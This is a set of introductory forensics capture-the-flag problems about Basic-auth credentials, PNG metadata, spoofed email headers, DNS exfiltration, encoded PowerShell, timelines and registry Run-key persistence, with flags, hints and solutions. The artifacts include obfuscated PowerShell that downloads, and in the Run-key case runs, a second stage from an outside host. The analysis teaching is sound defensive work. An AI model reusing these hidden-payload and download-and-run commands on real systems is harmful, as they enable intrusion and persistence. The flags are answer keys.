---
category: forensics
---

:::problem
id: ctf-for-basic-auth
title: Captured in transit
difficulty: 1
tags: http, credentials
flag: CY{b4s1c_4uth_1s_pl41nt3xt}
--- prompt
A packet capture from the guest Wi-Fi contains this unencrypted HTTP request:

```http
GET /backups/latest.tar.gz HTTP/1.1
Host: nas01.larkspur.example
User-Agent: curl/8.10.1
Authorization: Basic c3ZjLWJhY2t1cDpDWXtiNHMxY180dXRoXzFzX3BsNDFudDN4dH0=
Accept: */*
```

The flag is the service account's password.
--- hint
HTTP Basic authentication is `Base64(username:password)`.
--- solution
Decoding the Authorization header gives `svc-backup:` followed by the password, which is the flag. Basic authentication only encodes credentials, so over plain HTTP anyone on the network can read them. Use TLS, and better, token-based authentication.
:::

:::problem
id: ctf-for-png
title: A picture with a comment
difficulty: 1
tags: file formats, metadata
flag: CY{m3tad4ta_t3lls_t4l3s}
--- prompt
An image posted on Larkspur's public blog was exported straight from a designer's laptop. Here are its first bytes:

```
00000000  89 50 4e 47 0d 0a 1a 0a 00 00 00 0d 49 48 44 52  |.PNG........IHDR|
00000010  00 00 02 80 00 00 01 e0 08 02 00 00 00 ba b3 4b  |...............K|
00000020  b3 00 00 00 20 74 45 58 74 43 6f 6d 6d 65 6e 74  |.... tEXtComment|
00000030  00 43 59 7b 6d 33 74 61 64 34 74 61 5f 74 33 6c  |.CY{m3tad4ta_t3l|
00000040  6c 73 5f 74 34 6c 33 73 7d 55 a8 f0 04 00 00 00  |ls_t4l3s}U......|
00000050  28 49 44 41 54 d4 43 0e c7 c2 a4 8c 5e fc 0c f0  |(IDAT.C.....^...|
00000060  50 4f f3 3d 0d 40 48 5c ac 3e 57 79 77 e4 1f 8c  |PO.=.@H\.>Wyw...|
```
--- hint
The file starts with the PNG signature. PNG files are made of chunks: a length, a four-letter type, the data and a CRC.
--- hint
Look for a `tEXt` chunk and read the ASCII column.
--- solution
After the `IHDR` header chunk comes a `tEXt` chunk with the keyword `Comment` and the flag as its text. Images often carry metadata (comments, author names, GPS positions, software versions) that leaks information; strip it before publishing.
:::

:::problem
id: ctf-for-email
title: Who really sent it?
difficulty: 2
tags: email, headers, phishing
flag: CY{203.0.113.200}
--- prompt
Accounts payable received an urgent request from the "CFO". The headers:

```
Received: from mx-out.cheap-mailer.example (mx-out.cheap-mailer.example [198.51.100.23])
        by mx1.larkspur.example with ESMTPS id 4Xk2; Mon, 30 Nov 2026 08:14:52 +0000
Received: from [10.13.37.4] (unknown [203.0.113.200])
        by mx-out.cheap-mailer.example with ESMTPSA id 77aa; Mon, 30 Nov 2026 08:14:50 +0000
Authentication-Results: mx1.larkspur.example; spf=fail smtp.mailfrom=larkspur-labs.example; dkim=none; dmarc=fail header.from=larkspur.example
From: "Tamsin Keller (CFO)" <t.keller@larkspur.example>
Reply-To: tamsin.keller.cfo@freemail.example
To: accounts-payable@larkspur.example
Subject: Urgent: supplier bank details change
Message-ID: <a81b2@cheap-mailer.example>
X-Mailer: BulkSender 3.1
```

The flag is the public IP address of the machine where the message **originated**, wrapped as `CY{ip}`.
--- hint
Received headers are added at each hop, newest at the top. Read them from the bottom up.
--- hint
The private address in square brackets is the sender's own view of itself; the public one in parentheses is what the relay saw.
--- solution
Reading the Received headers bottom-up, the first hop shows the bulk mailer accepting the message from a client at **203.0.113.200** (its private address 10.13.37.4 is meaningless outside its network). Then the bulk mailer (198.51.100.23) relayed it to Larkspur. SPF and DMARC failed, and the Reply-To points to a free-mail address: a textbook business email compromise attempt.
:::

:::problem
id: ctf-for-dns-exfil
title: Data in the names
difficulty: 2
tags: dns, exfiltration
flag: CY{dns_c4rr13s_m0re_th4n_n4m3s}
--- prompt
DNS logs from a finance workstation, shortly before ransomware hit:

```
2026-11-30T02:14:08Z fin-ws-042 A 03.5f6e346d33737d.t.exfil-cdn.example
2026-11-30T02:14:08Z fin-ws-042 A www.larkspur.example
2026-11-30T02:14:10Z fin-ws-042 A login.microsoftonline.com
2026-11-30T02:14:11Z fin-ws-042 A 00.43597b646e735f63.t.exfil-cdn.example
2026-11-30T02:14:12Z fin-ws-042 A updates.example.org
2026-11-30T02:14:13Z fin-ws-042 A 01.3472723133735f6d.t.exfil-cdn.example
2026-11-30T02:14:14Z fin-ws-042 A mail.larkspur.example
2026-11-30T02:14:16Z fin-ws-042 A 02.3072655f7468346e.t.exfil-cdn.example
2026-11-30T02:14:16Z fin-ws-042 A www.larkspur.example
```

Something was smuggled out. Recover it.
--- hint
Look at the queries to one unusual domain. The first label looks like a sequence number.
--- hint
Sort the chunks by sequence number, join them, and decode the hex.
--- solution
The queries to `t.exfil-cdn.example` carry a two-digit sequence number and a hex chunk. Sorted by sequence and concatenated, the hex decodes to the flag. DNS tunnelling looks like many unique, random-looking subdomains of one rare domain.
:::

:::problem
id: ctf-for-powershell
title: Encoded, not hidden
difficulty: 2
tags: powershell, deobfuscation
flag: CY{3nc0d3d_n0t_h1dd3n}
--- prompt
Event 4688 on a finance laptop recorded this command line, launched by WINWORD.EXE:

```
powershell.exe -NoP -W Hidden -enc JABjACAAPQAgAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ADsAIAAkAGYAIAA9ACAAJwBDAFkAewAzAG4AYwAwAGQAMwBkAF8AbgAwAHQAXwBoADEAZABkADMAbgB9ACcAOwAgACQAYwAuAEQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB4AHgAcAA6AC8ALwAyADAAMwAuADAALgAxADEAMwAuADEAMgAvAHMALgBwAHMAMQAnACkAIAB8ACAATwB1AHQALQBOAHUAbABsAA==
```

What was the script carrying?
--- hint
`-enc` is short for `-EncodedCommand`: Base64 of UTF-16LE text.
--- hint
Decode the Base64, then decode the bytes as UTF-16LE (not UTF-8).
--- solution
Decoding the Base64 as UTF-16LE reveals a script that sets `$f` to the flag and downloads a second stage. Encoding hides nothing from analysts, but it does defeat naive string matching, which is why script-block logging (event 4104) is so valuable.
:::

:::problem
id: ctf-for-timeline
title: Patient zero
difficulty: 2
tags: timelines, time zones
flag: CY{tky-ws-07}
--- prompt
Four systems, four time formats. Which host was compromised **first**? The flag is its hostname: `CY{hostname}`.

| Source | Raw timestamp | Event |
|---|---|---|
| web01 (Apache, UTC) | `2026-11-30 03:10:00Z` | First request to /uploads/img.php?c=id |
| tky-ws-07 (EDR, Tokyo office, UTC+9) | `2026-11-30 11:50:00 +09:00` | EXCEL.EXE spawns powershell.exe -enc ... |
| vpn01 (Unix epoch, UTC) | `1796007900` | VPN login for adm-tkeller from 203.0.113.45 |
| lon-fs-02 (local, UTC+0) | `30/11/2026 03:20:00` | RDP logon as adm-tkeller from tky-ws-07 |
--- hint
Convert every timestamp to UTC before comparing.
--- hint
11:50 at UTC+9 is 02:50 UTC.
--- solution
In UTC: tky-ws-07 at **02:50** (11:50 in Tokyo), the VPN login at 03:05, web01 at 03:10 and lon-fs-02 at 03:20. Read raw, the Tokyo event looks like the last of the day; normalised, it's patient zero, and the later RDP logon came from it.
:::

:::problem
id: ctf-for-runkey
title: It runs at every logon
difficulty: 3
tags: persistence, registry, deobfuscation
flag: CY{r3g1stry_runs_th3_sh0w}
--- prompt
A registry export from a compromised laptop:

```
Windows Registry Editor Version 5.00

[HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run]
"OneDrive"="C:\\Users\\r.okafor\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe /background"
"WinUpdateHelper"="powershell -w hidden -c \"$s='=kyJyU2ZhR3cvUGbw1WY4VWXusVZ0FGZwVXLuR2Yv8iOzBHe4h2JocmbpJHdTRWYvxmb39GRukCduVWasNkYldlL0VmTgQ3YlpmYP1ydl5EKggVRJpQf3BDaz91MoR3Xz5Wdy9VeyR3cxc2MytXWDByI';iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(-join($s[-1..-($s.Length)]))))\""
```

What does the suspicious entry run?
--- hint
`$s[-1..-($s.Length)]` walks the string backwards: the stored text is reversed.
--- hint
Reverse the string, then Base64-decode it (as UTF-8).
--- solution
`WinUpdateHelper` is a Run-key persistence entry. The PowerShell reverses `$s`, Base64-decodes it and executes the result with `iex`. Doing the same (without executing!) reveals a comment containing the flag and a download of a second stage. Run keys are among the first places to check for persistence.
:::
